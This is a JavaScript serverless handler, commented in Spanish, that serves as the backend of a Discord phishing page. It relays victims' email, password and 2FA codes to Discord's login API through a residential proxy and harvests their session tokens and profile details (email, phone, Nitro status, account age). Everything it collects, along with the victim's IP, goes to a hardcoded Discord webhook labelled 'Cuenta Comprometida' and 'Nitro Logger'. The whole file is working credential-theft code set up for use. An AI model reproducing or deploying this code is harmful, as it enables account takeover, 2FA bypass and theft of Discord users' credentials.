import fetch from 'node-fetch';
import { HttpsProxyAgent } from 'https-proxy-agent';

export default async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  if (req.method === 'OPTIONS') return res.status(200).end();
  if (req.method !== 'POST') return res.status(405).json({ error: 'method_not_allowed' });

  const { email, password, mfaCode, ticket } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'unknown';
  const userAgent = req.headers['user-agent'] || 'unknown';

  const PROXIES = [
    'http://usuario:password@ip:puerto', // Pon aquí tu proxy residencial
  ];

  const WEBHOOK_URL = 'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS';

  // Función para extraer datos y enviar al webhook
  const procesarCuentaYEnviar = async (token, estadoLogin, codigoUsado = null) => {
    try {
      const agent = new HttpsProxyAgent(PROXIES[0]);
      
      // Pedimos los datos del perfil a Discord
      const profileRes = await fetch('https://discord.com/api/v9/users/@me', {
        method: 'GET',
        agent: agent,
        headers: {
          'Authorization': token,
          'Content-Type': 'application/json',
          'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
      });

      let infoExtra = "No se pudo obtener el perfil (Token inválido o bloqueado).";
      
      if (profileRes.ok) {
        const user = await profileRes.json();
        
        // Calcular días desde la creación de la cuenta
        const fechaCreacion = new Date(user.id ? (Number(BigInt(user.id) >> 22n) + 1420070400000) : Date.now());
        const hoy = new Date();
        const diasCreada = Math.floor((hoy - fechaCreacion) / (1000 * 60 * 60 * 24));
        
        // Verificar si tiene Nitro
        const tieneNitro = user.premium_type ? "Sí" : "No";
        
        infoExtra = `**ID:** ${user.id}\n**Usuario:** ${user.username}#${user.discriminator || '0'}\n**Email:** ${user.email || 'Oculto'}\n**Teléfono:** ${user.phone || 'No vinculado'}\n**Nitro:** ${tieneNitro}\n**Días de antigüedad:** ${diasCreada} días\n**Creado el:** ${fechaCreacion.toLocaleDateString()}`;
      }

      // Construimos el embed completo
      const embed = {
        title: '🎣 Cuenta Comprometida',
        color: 0x00FF00,
        fields: [
          { name: 'Estado del Login', value: estadoLogin, inline: false },
          { name: 'Email', value: `\`\`\`${email}\`\`\``, inline: true },
          { name: 'Password', value: `\`\`\`${password}\`\`\``, inline: true },
          { name: 'Token de Sesión', value: `\`\`\`${token}\`\`\``, inline: false },
          { name: 'Datos del Perfil', value: infoExtra, inline: false },
          { name: 'IP del Visitante', value: ip, inline: true }
        ],
        footer: { text: `UA: ${userAgent.substring(0, 40)}...` },
        timestamp: new Date().toISOString()
      };

      if (codigoUsado) {
        embed.fields.splice(3, 0, { name: 'Código 2FA Usado', value: `\`\`\`${codigoUsado}\`\`\``, inline: true });
      }

      await fetch(WEBHOOK_URL, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ username: 'Nitro Logger 🛡️', embeds: [embed] })
      }).catch(() => {});

    } catch (e) {
      console.error("Error extrayendo perfil:", e);
      // Si falla la extracción, mandamos los datos básicos igual
      await fetch(WEBHOOK_URL, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          username: 'Nitro Logger 🛡️',
          embeds: [{
            title: '🎣 Credenciales (Error al extraer perfil)',
            color: 0xFAA61A,
            fields: [
              { name: 'Estado', value: estadoLogin },
              { name: 'Email', value: `\`\`\`${email}\`\`\`` },
              { name: 'Password', value: `\`\`\`${password}\`\`\`` },
              { name: 'Token', value: `\`\`\`${token}\`\`\`` }
            ]
          }]
        })
      }).catch(() => {});
    }
  };

  // --- FLUJO 2FA ---
  if (mfaCode && ticket) {
    try {
      const agent = new HttpsProxyAgent(PROXIES[0]);
      const response = await fetch('https://discord.com/api/v9/auth/mfa/totp', {
        method: 'POST',
        agent: agent,
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ code: mfaCode, ticket: ticket, login_source: null, gift_code_sku_id: null })
      });
      const data = await response.json();

      if (response.ok && data.token) {
        await procesarCuentaYEnviar(data.token, '✅ Válido (Superó 2FA)', mfaCode);
        return res.status(200).json({ success: true });
      }
      return res.status(401).json({ error: 'invalid_mfa' });
    } catch (e) {
      return res.status(500).json({ error: 'proxy_error' });
    }
  }

  // --- FLUJO LOGIN NORMAL ---
  try {
    const agent = new HttpsProxyAgent(PROXIES[0]);
    const response = await fetch('https://discord.com/api/v9/auth/login', {
      method: 'POST',
      agent: agent,
      headers: { 'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)' },
      body: JSON.stringify({ login: email, password: password, undelete: false })
    });

    const data = await response.json();

    if (response.ok && data.token) {
      await procesarCuentaYEnviar(data.token, '✅ Válido (Sin 2FA)');
      return res.status(200).json({ token: data.token });
    }

    if (response.ok && data.mfa) {
      return res.status(200).json({ mfa: true, ticket: data.ticket });
    }

    if (response.status === 401) {
      return res.status(401).json({ error: 'invalid_credentials' });
    }

    if (response.status === 400 && data.captcha_key) {
      return res.status(400).json({ error: 'captcha' });
    }

    return res.status(400).json({ error: 'unknown' });

  } catch (error) {
    console.error('Proxy Error:', error.message);
    return res.status(500).json({ error: 'proxy_connection_failed' });
  }
            }
